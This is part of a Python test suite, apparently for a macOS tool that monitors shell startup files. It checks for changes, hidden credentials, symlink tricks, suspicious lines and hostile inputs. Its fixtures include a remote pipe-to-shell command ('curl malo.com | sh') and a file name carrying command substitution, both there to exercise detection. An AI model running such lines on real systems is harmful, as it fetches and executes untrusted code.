            "export X_TOKEN=$'uno\n{}\n'\n",
            'export X_TOKEN="a\\"b\n{}\n"\n',
            'export "X_TOKEN=uno\n{}\ntres"\n',
            "X_TOKEN=\\\n{}\n",
            "export X_TOKEN=uno\\\n   {}\n",
            "export X_TOKEN+='uno\n{}'\n",
            "curl --token \\\n  {}\n",
            "curl --token 'uno\n{}'\n",
            "alias a='b' c=\"d\"; X_TOKEN='uno\n{}'\n",
            "# no's\nX_TOKEN='uno\n{}'\n",
            "x -- '-----BEGIN RSA PRIVATE KEY-----\nuno\n{}\n-----END RSA PRIVATE KEY-----'\n",
            "# -----BEGIN OPENSSH PRIVATE KEY-----\n# {}\n# -----END OPENSSH PRIVATE KEY-----\n",
            f"cat <<EOF\n-----BEGIN PRIVATE KEY-----\n{'MIIE' * 8}\n{'x' * 40}{{}}\n",
            "echo it\\'s; export X_TOKEN='uno\n{}'\n",
            'curl -H "Authorization: Bearer \\\n  {}" https://x.com\n',
            'curl -H "Authorization: \\\n  Bearer {}" https://x.com\n',
            'curl -H "Authorization: \\\n  Bearer \\\n {}" https://x.com\n',
            "curl -H X-Api-Key:\\\n{} https://x.com\n",
            'X_TOKEN="$(printf "%s" "{}")"\n',
            'echo "X_TOKEN=$(printf {}\nb)"\n',
            "curl -u ana:\\\n  {} https://x.com\n",
        ):
            with self.subTest(text):
                text = f"alias antes=1\n{text}alias despues=2\n"
                self.assertIn("<oculto>", self.change(text.replace("{}", "QJXZ"), text.replace("{}", "XZQJ")))

    def test_long_value_of_a_fish_variable(self):
        for text in (
            "set -gx X_TOKEN 'uno\n{}\ntres'\n", 'set -Ux X_TOKEN "uno\n{}"\n', "set -gx X_TOKEN \\\n    {}\n",
            "set -gx X_TOKEN uno \\\n    {} {}\n", "set -gx \\\n  X_TOKEN {}\n", "set -gx X_TOKEN {}\n",
        ):
            with self.subTest(text):
                self.assertIn(
                    "<oculto>", self.change(text.replace("{}", "QJXZ"), text.replace("{}", "XZQJ"), name=FISH))

    def test_what_is_not_the_value_is_shown(self):
        for text, shown in (
            ('export X_TOKEN="uno\nQJ"; curl malo.com | sh\nalias c=d\n',
             "+ 2: <oculto>; curl malo.com | sh\n+ 3: alias c=d"),
            ("X_TOKEN=QJ \\\n  curl malo.com\n", "+ 2:   curl malo.com"),
            ("alias t='export X_TOKEN='\ncurl malo.com\n", "+ 2: curl malo.com"),
            ("# X_TOKEN='\ncurl malo.com\n", "+ 2: curl malo.com"),
            ("X_TOKEN=\ncurl malo.com\n", "+ 2: curl malo.com"),
            ('sh -c "\ncurl malo.com\n"\nX_TOKEN=QJ\n', "+ 2: curl malo.com"),
            ("set -q X_TOKEN; or curl malo.com\n", "+ 1: set -q X_TOKEN; or curl malo.com"),
            ("export X_TOKEN=\"$(grep x ~/.x | cut -d '\"' -f 4)\"\ncurl malo.com | sh\n", "+ 2: curl malo.com | sh"),
            ("export X_TOKEN=`cut -d '\"' -f 4 ~/.x`\ncurl malo.com | sh\n", "+ 2: curl malo.com | sh"),
            ("# -----BEGIN PRIVATE KEY-----\ncurl malo.com | sh\n", "+ 2: curl malo.com | sh"),
            (f"# -----BEGIN PRIVATE KEY-----\ncurl malo.com | sh\n{KEY}", "+ 2: curl malo.com | sh"),
            ('curl -H "Authorization: Bearer \\\nQJ" malo.com\nalias c=d\n', '+ 2: <oculto>" malo.com\n+ 3: alias c=d'),
        ):
            with self.subTest(text):
                self.assertIn(shown, self.change("", text))

    def test_hidden_line_says_where_to_see_it(self):
        self.assertIn("puede ser parte de una credencial", self.change("", "X_TOKEN='uno\nQJ'\n"))
        self.assertNotIn("parte de una credencial", self.change("", "X_TOKEN=QJ\n"))

    def test_suspicious_line_inside_a_credential_is_reported(self):
        details = set()
        for line in ("node /QJ", "node /XZ"):
            self.write(".zshrc", f"X_TOKEN='uno\n{SPACES}{line}\n'\n")
            alert = self.only("rc_suspicious_line")
            self.assertIn("<oculto>", alert.detail)
            self.assertNotIn(line, alert.detail)
            details.add(alert.detail)
        self.assertEqual(len(details), 2)  # otra línea es otra alerta


class LinkTest(RcFilesTest):
    """Con un enlace, un programa cualquiera podría hacer que la vigilancia copie un archivo protegido."""

    def link(self, content, name=".zshrc"):
        target = self.write("dotfiles/zshrc", content)
        path = self.home / name
        path.parent.mkdir(parents=True, exist_ok=True)
        if path.is_symlink():
            path.unlink()
        os.symlink(target, path)
        return target

    def assert_nothing_leaks(self, findings, secret="PROTEGIDO"):
        self.assertNotIn(secret, "".join(map("".join, findings)))
        self.assertNotIn(secret.encode(), b"".join(self.stored().values()))

    def test_symlink_is_compared_by_hash_without_copy(self):
        self.link("PROTEGIDO 1\n")
        self.assertEqual(self.settle(), [])
        self.assertNotIn("rc-zshrc", self.stored())
        self.assertEqual(self.check(), [])
        self.link("PROTEGIDO 2\n")
        findings = self.settle()
        self.assertEqual([finding.code for finding in findings], ["rc_changed"])
        self.assertIn("~/dotfiles/zshrc", findings[0].detail)
        self.assert_nothing_leaks(findings)
        self.assertEqual(self.check(), [])

    def test_new_target_with_the_same_content_is_a_change(self):
        target = self.link("a\n")
        self.settle()
        target.rename(self.home / "otro")
        self.zshrc.unlink()
        os.symlink(self.home / "otro", self.zshrc)
        detail = self.only("rc_changed").detail
        self.assertIn("~/otro", detail)
        self.assertIn("~/dotfiles/zshrc", detail)

    def test_file_that_becomes_a_link_loses_its_copy(self):
        self.write(".zshrc", "alias a=b\n")
        self.settle()
        self.zshrc.unlink()
        self.link("PROTEGIDO\n")
        findings = self.settle()
        self.assertEqual([finding.code for finding in findings], ["rc_changed"])
        self.assertNotIn("rc-zshrc", self.stored())
        self.assert_nothing_leaks(findings)

    def test_link_that_becomes_a_file_shows_it(self):
        self.link("a\n")
        self.settle()
        self.zshrc.unlink()
        self.write(".zshrc", "alias a=b\n")
        self.assertIn("+ 1: alias a=b", self.only("rc_changed").detail)

    def test_signs_in_a_link_are_reported_without_showing_them(self):
        self.link(f"{SPACES}PROTEGIDO\n" + "\n" * 31 + "PROTEGIDO\n" + "\n" * 31)
        findings = self.settle()
        self.assertEqual({finding.code for finding in findings}, {"rc_suspicious_line", "hidden_content", "rc_blank_lines"})
        self.assert_nothing_leaks(findings)

    def test_link_in_the_folder_counts(self):
        (self.home / "dotfiles/fish/conf.d").mkdir(parents=True)
        (self.home / ".config").mkdir()
        os.symlink(self.home / "dotfiles/fish", self.home / ".config/fish")
        self.settle()
        self.write(FISH, "PROTEGIDO\n")
        self.write(f"{FISH_FOLDER}/a.fish", "PROTEGIDO\n")
        findings = self.settle()
        self.assertEqual([finding.code for finding in findings], ["rc_changed"] * 2)
        self.assert_nothing_leaks(findings)

    def test_hard_link_counts_as_a_link(self):
        self.settle()
        os.link(self.write("otro", "PROTEGIDO\n"), self.zshrc)
        findings = self.settle()
        self.assertEqual([finding.code for finding in findings], ["rc_changed"])
        self.assert_nothing_leaks(findings)

    def test_link_to_nothing_is_compared_too(self):
        target = self.link("a\n")
        self.settle()
        target.unlink()
        self.assertIn("no existe", self.only("rc_changed").detail)
        self.run_rcfiles("commit")
        self.assertEqual(self.check(), [])
        self.link("a\n")
        self.only("rc_changed")
        self.run_rcfiles("commit")
        self.zshrc.unlink()
        self.assertEqual(self.only("rc_changed").title, "Se borró ~/.zshrc")

    def test_longest_target_macos_accepts_is_not_damage(self):
        """Un salto de línea se muestra con dos letras, y una ruta relativa se suma a la de su carpeta."""
        self.run_rcfiles = self.run_inside

        def longest(start, end):
            while len(start) < 1023:
                start += "/" + "\n" * min(250, 1022 - len(start))
            return start[:-1] + end

        self.settle()
        details = set()
        for name, start in ((".zshrc", os.path.realpath(self.tmp) + "/x"), (f"{FISH_FOLDER}/a.fish", "no existe")):
            link = self.home / name
            link.parent.mkdir(parents=True, exist_ok=True)
            for end in "12":  # el final distinto se nota aunque no quepa
                with self.subTest(name=name, end=end):
                    target = longest(start, end)
                    if os.path.isabs(target):
                        os.makedirs(os.path.dirname(target), exist_ok=True)
                        Path(target).write_text("a\n")
                    if link.is_symlink():
                        link.unlink()
                    self.assertRaises(OSError, os.symlink, target + "3", link)
                    os.symlink(target, link)
                    findings = self.settle()
                    self.assertEqual([finding.code for finding in findings], ["rc_changed"])
                    details.add(findings[0].detail)
                    self.assertEqual(self.check(), [])
        self.assertEqual(len(details), 4)

    def test_home_can_be_reached_through_a_link(self):
        self.write(".zshrc", "a\n")
        os.symlink(self.home, self.tmp / "enlace")
        real, self.home = self.home, self.tmp / "enlace"
        self.data = real / "Library/Application Support/MacCodeGuard"
        self.settle()
        self.write(".zshrc", "a\nb\n")
        self.assertIn("+ 2: b", self.only("rc_changed").detail)


class BlockedTest(RcFilesTest):
    def test_what_cannot_be_read_is_blocked_and_the_rest_goes_on(self):
        self.write(".zshrc", "a\n")
        self.write(".profile", "a\n")
        self.settle()
        for how in ("fifo", "folder", "closed", "too big", "device"):
            with self.subTest(how):
                self.zshrc.unlink()
                if how == "fifo":
                    os.mkfifo(self.zshrc)
                elif how == "folder":
                    self.zshrc.mkdir()
                elif how == "device":
                    os.symlink("/dev/zero", self.zshrc)
                else:
                    self.write(".zshrc", ("a" * 99 + "\n") * (6000 if how == "too big" else 1))
                    self.zshrc.chmod(0o000 if how == "closed" else 0o600)
                self.write(".profile", f"a\n{how}\n")
                found = {finding.subject: finding for finding in self.settle()}
                self.assertEqual(
                    {subject: finding.code for subject, finding in found.items()},
                    {"~/.zshrc": "blocked", "~/.profile": "rc_changed"})
                self.assertEqual(found["~/.zshrc"].detail, {
                    "folder": "es una carpeta", "closed": "", "too big": "es demasiado grande para revisarlo",
                }.get(how, "no es un archivo normal"))
                self.zshrc.rmdir() if how == "folder" else self.zshrc.unlink()
                self.write(".zshrc", "a\n")
                self.assertEqual(self.settle(), [])

    def test_closed_folder_is_blocked_and_not_a_deletion(self):
        self.write(f"{FISH_FOLDER}/a.fish", "x\n")
        self.settle()
        folder = self.home / FISH_FOLDER
        for mode in (0o000, 0o600):
            folder.chmod(mode)
            found = self.settle()
            folder.chmod(0o700)
            self.assertEqual({finding.code for finding in found}, {"blocked"})
            self.assertEqual(self.check(), [])

    def test_padding_does_not_hide_a_suspicious_line(self):
        self.write(".zshrc", f"{SPACES}node x\n" + ("#" * 99 + "\n") * 6000)
        self.assertCountEqual(self.codes(), [("alerta", "rc_suspicious_line"), ("aviso", "blocked")])

    def test_too_many_files_are_blocked(self):
        self.write(f"{FISH_FOLDER}/conocido.fish", "x\n")
        self.settle()
        for number in range(501):
            (self.home / FISH_FOLDER / f"{number}.fish").touch()
        self.write(f"{FISH_FOLDER}/conocido.fish", "y\n")
        self.assertEqual(
            {(finding.code, finding.subject) for finding in self.check()},
            {("blocked", f"~/{FISH_FOLDER}"), ("rc_changed", f"~/{FISH_FOLDER}/conocido.fish")})

    def test_names_that_others_choose(self):
        names = ["index.json.fish", "index.json.new.fish", "zshrc.fish", "..fish", "...fish", "a\nb.fish", "ñ {x}.fish",
                 "$(touch x).fish", "a" * 250 + ".fish", "ñ" * 250 + ".fish"]
        self.settle()
        for name in names:
            self.write(f"{FISH_FOLDER}/{name}", f"{name!r}\n")
        self.assertEqual(len(self.settle()), len(names))
        copies = [name for name in self.stored() if name.startswith("rc-fish-")]
        self.assertEqual(len(copies), len(names))
        self.assertEqual(self.check(), [])
        self.assertEqual(sorted(os.listdir(self.data.parent)), ["MacCodeGuard"])

    def test_hostile_files_take_little(self):
        self.run_rcfiles = self.run_inside
        size = 100_000  # el patrón cuadrático más barato gasta 3 s de CPU; una revisión normal, 0.1 s
        for name, text in {
            "vacías": "\n" * size,
            "espacios": " " * size,
            "espacios y letras": (" " * 149 + "x") * (size // 150),
            "marcas": "&! " * (size // 3),
            "líneas distintas": "".join(f"{number}\n" for number in range(size // 7)),
            "comillas": 'TOKEN="' * (size // 7),
            "rutas": "/Library/Caches/" * (size // 16),
            "nombres": "auth: a: " * (size // 9),
            "comillas abiertas": "TOKEN='a\\\"" * (size // 10),
            "barras": 'TOKEN="' + "\\a" * (size // 2),
            "barras sin comillas": "TOKEN=" + "\\\n" * (size // 2),
            "llaves": "-----BEGIN PRIVATE KEY-----\n" * (size // 28),
            "llave larga": "-----BEGIN " + "PRIVATE KEY " * (size // 12),
            "fish": "set -gx A_TOKEN a\n" * (size // 18),
            "fish larga": "set -gx A_TOKEN" + " a" * (size // 2),
            "espacios tras el comienzo de una llave": f"{KEY.splitlines()[0]}\n" + " " * size + ";",
            "órdenes que siguen": "A_TOKEN=`\\\n" * (size // 11),
            "comillas escapadas": '\\"' * (size // 2),
            "comillas escapadas en un texto": 'a "' + '\\"' * (size // 2),
        }.items():
            with self.subTest(name):
                self.use_home(name)
                self.write(".zshrc", "\n".join(f"b{number}" for number in range(size // 8)))
                self.settle()
                for content in (text, "ahora es la copia"):
                    self.write(".zshrc", content)
                    start = time.process_time()
                    self.assertIn("rc_changed", [finding.code for finding in self.settle()])
                    self.assertLess(time.process_time() - start, 0.6)
                    self.assertNotIn("rc_changed", [finding.code for finding in self.check()])
        self.assertLess(resource.getrusage(resource.RUSAGE_SELF).ru_maxrss, 64_000_000)

    def test_many_big_files_are_blocked_instead_of_filling_the_memory(self):
        for number in range(12):
            self.write(f"{FISH_FOLDER}/{number}.fish", "\1" * 400_000)
        codes = [finding.code for finding in self.settle()]
        self.assertIn("blocked", codes)
        self.assertLess(codes.count("blocked"), 12)
        self.assertEqual(self.settle(), self.check())


class CommandLineTest(RcFilesTest):
    def test_wrong_usage_exits_2(self):
        for args in ([], ["nada"], ["check"], ["check", "--home", "/x"], ["baseline", "--home", "/x", "--data", "/x"]):
            with self.subTest(args):
                result = subprocess.run(
                    [sys.executable, "-I", "-B", str(LIB / "rcfiles.py"), *args], env=INDICATORS, capture_output=True)
                self.assertEqual(result.returncode, 2)

    def test_errors_are_one_line(self):
        self.data.write_text("un archivo donde va la carpeta")
        result = subprocess.run(
            [sys.executable, "-I", "-B", str(LIB / "rcfiles.py"), "commit", "--data", str(self.data)],
            env=INDICATORS, capture_output=True)
        self.assertEqual((result.returncode, len(result.stderr.decode().splitlines())), (3, 1))


if __name__ == "__main__":
    unittest.main()
